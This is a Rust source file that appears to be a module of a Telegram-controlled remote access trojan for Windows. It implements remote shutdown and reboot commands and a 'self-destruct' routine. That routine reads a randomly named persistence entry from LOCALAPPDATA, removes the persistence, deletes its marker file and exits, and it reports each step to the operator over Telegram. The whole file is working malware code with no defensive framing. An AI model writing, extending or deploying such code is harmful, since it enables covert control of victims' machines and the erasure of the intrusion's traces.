use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;

pub fn shutdown(client: &Client) {
    let _ = Command::new("shutdown").args(["/s", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Shutdown</b>\n<pre>initiated</pre>");
}

pub fn reboot(client: &Client) {
    let _ = Command::new("shutdown").args(["/r", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Reboot</b>\n<pre>initiated</pre>");
}

// FIX: read persistence name from file — cleanup knows the random name
pub fn kill(client: &Client) {
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>cleaning...</pre>");
    let name_file = format!("{}\\pers_name", std::env::var("LOCALAPPDATA").unwrap_or_default());
    let name = std::fs::read_to_string(&name_file).unwrap_or_default();
    if !name.is_empty() {
        crate::features::persist::cleanup_all(&name);
        let _ = std::fs::remove_file(&name_file);
    }
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>done</pre>");
    std::process::exit(0);
}
